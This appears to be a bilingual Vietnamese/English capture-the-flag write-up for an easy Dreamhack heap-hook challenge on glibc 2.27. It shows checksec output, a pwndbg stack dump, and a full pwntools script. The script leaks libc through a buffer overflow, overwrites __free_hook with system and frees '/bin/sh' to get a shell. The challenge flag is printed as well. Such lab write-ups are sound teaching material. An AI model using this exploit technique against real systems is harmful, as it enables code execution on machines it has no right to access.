 [CTF] - [HOF]

> **Meta Info**
> - **Author:** Hoan (KMA)
> - **Difficulty:** Easy
> - **Flag:** `DH{a8529ace5e50480658a645aa1a1c88291784335c1c54c5b89d0f43ad1893730c}`
---

## PHẦN 1: PHÂN TÍCH BÀI (Challenge Analysis)

### 1. Thông tin chung & Checksec
- **File nhận được:** `hof`, `hof.c ` , `Dockerfile` 
- **Kết quả checksec:**
  ```bash
      Arch:     amd64-64-little
      RELRO:    Practice RELRO
      Stack:    Canary found 
      NX:       NX enabled
      PIE:      PIE enabled

### 2. Phân tích tĩnh : 
- Mỗi khi dùng `free` hoặc `malloc` ,.. liên quan đến `heap` trước khi chương trình thực hiện nó phải kiểm tra xem `hook` trong đó có địa chỉ nào không , nếu có chương trình lập tức nhảy tới địa chỉ đó 
- Kể từ phiên bản libc 2.34 lên thì không còn hook nữa 
- Chall này là 1 bài điển hình của `hook overflow` khi cho lỗi `bof` cũng như cho ghi và thay đổi giá trị tại ô địa chỉ bất kì 

## PHẦN 2: HƯỚNG VÀ CÁCH GIẢI :
---
### 1. Ý tưởng :
-  Đầu tiên chắc chắn bài cần có `libc` để có thể gọi `system` , ở lần nhập đầu tiên có lỗi `bof` : 
```
 puts("[1] Stack buffer overflow");
  printf("Buf: ");
  read(0, buf, 0x100);
  printf("Buf: %s\n", buf);
```
- Thay vì ta ghi đè `RIP` ta nên `leak libc` ở bước này , khi `gdb` ta có thể thấy nhiều địa chỉ `libc` ở trên `stack` nhưng những địa chỉ đó khi chạy trên `local` có thể đúng , khi lên máy chủ nó sẽ không chắc sẽ đúng , vậy nên cần 1 địa chỉ mà chắc chắn sẽ luôn chứa địa chỉ `libc` , đó là `RIP` 
```
pwndbg> stack 20
00:0000│ rsp 0x7ffc4008a270 —▸ 0x7ffc4008a2d8 —▸ 0x7ffc4008a3a8 —▸ 0x7ffc4008c06f ◂— '/home/nguyenngochoan/dreamhack/fho/fho_patched'
01:0008│-048 0x7ffc4008a278 ◂— 1
02:0010│ rsi 0x7ffc4008a280 ◂— 0x4141414141414141 ('AAAAAAAA')
... ↓        7 skipped
0a:0050│ rbp 0x7ffc4008a2c0 ◂— 0x4141414141414141 ('AAAAAAAA')
0b:0058│+008 0x7ffc4008a2c8 —▸ 0x7d8a4c221bf7 (__libc_start_main+231) ◂— mov edi, eax
0c:0060│+010 0x7ffc4008a2d0 ◂— 0x2000000000
0d:0068│+018 0x7ffc4008a2d8 —▸ 0x7ffc4008a3a8 —▸ 0x7ffc4008c06f ◂— '/home/nguyenngochoan/dreamhack/fho/fho_patched'
0e:0070│+020 0x7ffc4008a2e0 ◂— 0x100000000
0f:0078│+028 0x7ffc4008a2e8 —▸ 0x5ae93b0008ba (main) ◂— push rbp
10:0080│+030 0x7ffc4008a2f0 ◂— 0
11:0088│+038 0x7ffc4008a2f8 ◂— 0xde655ddf188dcec2
12:0090│+040 0x7ffc4008a300 —▸ 0x5ae93b0007b0 (_start) ◂— xor ebp, ebp
13:0098│+048 0x7ffc4008a308 —▸ 0x7ffc4008a3a0 ◂— 1
```
- Sau đó có thể dễ dàng tính ra `libc.address` 
- Lần nhập 2 chương trình cho ta nhập 1 địa chỉ bất kì , sau đó ghi dữ liệu vào đó , vì dùng `scanf` nên khi đổ địa chỉ vào cần dùng cú pháp :
```
str().encode()
```
- Ở bước này ta nhập và thay đổi địa chỉ của `free_hook` =  `system` 
- Sau đó ở lần nhập thứ 3 , chương trình cho ta `free(agr)` , mà cái `agr` là thứ mà ta nhập , điều đó nghĩa là khi đã thay đổi `hook` ở bước trên bây giờ chương trình sẽ bẻ luồng thành `system(agr)` , ta đơn giản cần nhập chuỗi `/bin/sh` có trong `libc` là có thể lấy được `shell` 

### 2. Kịch bản khai thác : 
```
#!/usr/bin/env python3

from pwn import *

exe = ELF("./fho_patched")
libc = ELF("./libc-2.27.so")
ld = ELF("./ld-2.27.so")

context.binary = exe 
p = process(exe.path)
#p = remote('host3.dreamhack.games', 11259)
gdb.attach(p,gdbscript='''
    b * main+134
    b * main+211

    c
''')


p.sendafter(b'Buf: ',b'A' * 0x48)
p.recvuntil(b'A' * 0x48)
libc_leak = u64(p.recvuntil(b'\n',drop = True).ljust(8,b'\x00'))
libc.address = libc_leak - 0x21bf7
log.info(f'libc leak : {hex(libc_leak)}')
log.info(f'libc adr : {hex(libc.address)}')

payload = str(libc.sym['__free_hook']).encode()
p.sendlineafter(b'To write: ',payload)

payload = str(libc.sym['system']).encode() 
p.sendlineafter(b'With: ',payload)

payload = str(next(libc.search(b'/bin/sh\x00'))).encode()
p.sendlineafter(b'To free: ',payload)


p.interactive()
```